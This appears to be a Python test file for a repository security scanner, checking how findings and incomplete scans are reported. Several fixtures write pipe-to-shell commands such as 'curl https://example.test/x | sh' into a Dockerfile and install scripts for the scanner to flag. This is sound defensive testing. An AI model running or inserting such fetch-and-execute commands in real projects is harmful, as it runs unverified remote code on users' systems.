from helpers import FAKE_AWS_KEY, FolderCase
from repoguard.engine.model import Outcome
from repoguard.report import MAX_EVIDENCE_LINE, MAX_EVIDENCE_LINES
from repoguard.report.text import render, view
from repoguard.session import inspect_url
from test_retrieval import FakeNet

DOCKERFILE = (
    "FROM debian\n"
    "RUN apt-get update && apt-get install -y \\\n"
    "    curl \\\n"
    "    && curl -fsSL https://example.test/setup.sh | bash - \\\n"
    "    && rm -rf /var/lib/apt/lists/*\n"
)


class PresentationTests(FolderCase):
    def fields(self, rule="code.remote_code_execution_chain"):
        report = self.scan()
        finding = next(f for f in report.findings if f.rule_id == rule)
        shown = next(f for f in view(report)["findings"] if dict(f["fields"])["Rule"].startswith(rule))
        return report, finding, dict(shown["fields"])

    def test_unavailable_repository_shows_reason_once(self):
        work = self.base / "work"
        work.mkdir()
        report = inspect_url("https://github.com/owner/missing", client_factory=FakeNet({}).client,
                             workspace_base=work)
        self.assertEqual(report.outcome, Outcome.INCOMPLETE)
        self.assertEqual(len(report.gaps), 4)
        data = view(report)
        reason = "The project was not found or is not public."
        self.assertEqual(data["outcome"], "SCAN INCOMPLETE")
        self.assertEqual(data["incomplete"][0], f"Why it is incomplete: {reason}")
        self.assertIn("may not exist, may be private", data["incomplete"][1])
        self.assertEqual(data["gaps"], [f"Failed - {reason} (all checks)"])
        self.assertEqual({status for _, status, _ in data["coverage"]}, {"Incomplete"})
        text = render(report)
        self.assertLess(text.index(reason), text.index("Coverage"))
        self.assertNotIn("4 failed", text)

    def test_other_whole_scan_failure_is_shown_at_top(self):
        work = self.base / "work"
        work.mkdir()
        net = FakeNet({"https://api.github.com/repos/owner/repo": (503, b"", {})})
        report = inspect_url("https://github.com/owner/repo", client_factory=net.client, workspace_base=work)
        data = view(report)
        self.assertEqual(data["incomplete"], ["Why it is incomplete: The server returned an error (503)."])
        self.assertEqual(data["gaps"], ["Failed - The server returned an error (503). (all checks)"])

    def test_multiline_command_shows_later_lines(self):
        self.write("Dockerfile", DOCKERFILE)
        report, finding, fields = self.fields()
        self.assertEqual(finding.line, 2)
        self.assertEqual(fields["Where"], "Dockerfile, line 2")
        expected = [f"{n} | {line}" for n, line in enumerate(DOCKERFILE.splitlines()[1:], 2)]
        self.assertEqual(fields["Code"].split("\n"), expected)
        self.assertIn("4 |     && curl -fsSL https://example.test/setup.sh | bash - \\", fields["Code"])
        self.assertIn("    Code:\n" + "".join(f"      {row}\n" for row in expected), render(report))

    def test_long_multiline_command_is_bounded_around_the_match(self):
        body = [f"  step{n} && \\" for n in range(200)]
        body[150] = "  curl https://example.test/x | sh && \\"
        body[151] = "  " + "y " * 2500 + "\\"
        self.write("install.sh", "\n".join(["echo start && \\", *body, "  true", ""]))
        _, finding, fields = self.fields()
        rows = fields["Code"].split("\n")
        numbered = [row for row in rows if row != "…"]
        self.assertEqual(finding.line, 1)
        self.assertEqual(len(numbered), MAX_EVIDENCE_LINES)
        self.assertTrue(numbered[0].startswith("1 | echo start"))
        self.assertIn("152 |   curl https://example.test/x | sh && \\", numbered)
        self.assertIn("…", rows)
        self.assertTrue(all(len(row.split(" | ", 1)[1]) <= MAX_EVIDENCE_LINE + 1 for row in numbered))
        self.assertTrue(any(row.startswith("153 | ") and row.endswith("…") for row in numbered))

    def test_multiline_evidence_is_masked_and_cleaned(self):
        self.write("install.sh", f"echo {FAKE_AWS_KEY} \x1b[31m \\\n\t&& curl https://example.test/x | sh\n")
        _, _, fields = self.fields()
        self.assertNotIn(FAKE_AWS_KEY, fields["Code"])
        self.assertNotIn("\x1b", fields["Code"])
        self.assertEqual(fields["Code"].split("\n")[1], "2 |     && curl https://example.test/x | sh")

    def test_single_line_finding_is_unchanged(self):
        self.write("install.sh", "echo hi\n  curl https://example.test/x | sh\n")
        report, finding, fields = self.fields()
        self.assertEqual(finding.line, 2)
        self.assertEqual(fields["Where"], "install.sh, line 2")
        self.assertEqual(fields["Code"], "curl https://example.test/x | sh")
        self.assertIn("    Code: curl https://example.test/x | sh\n", render(report))
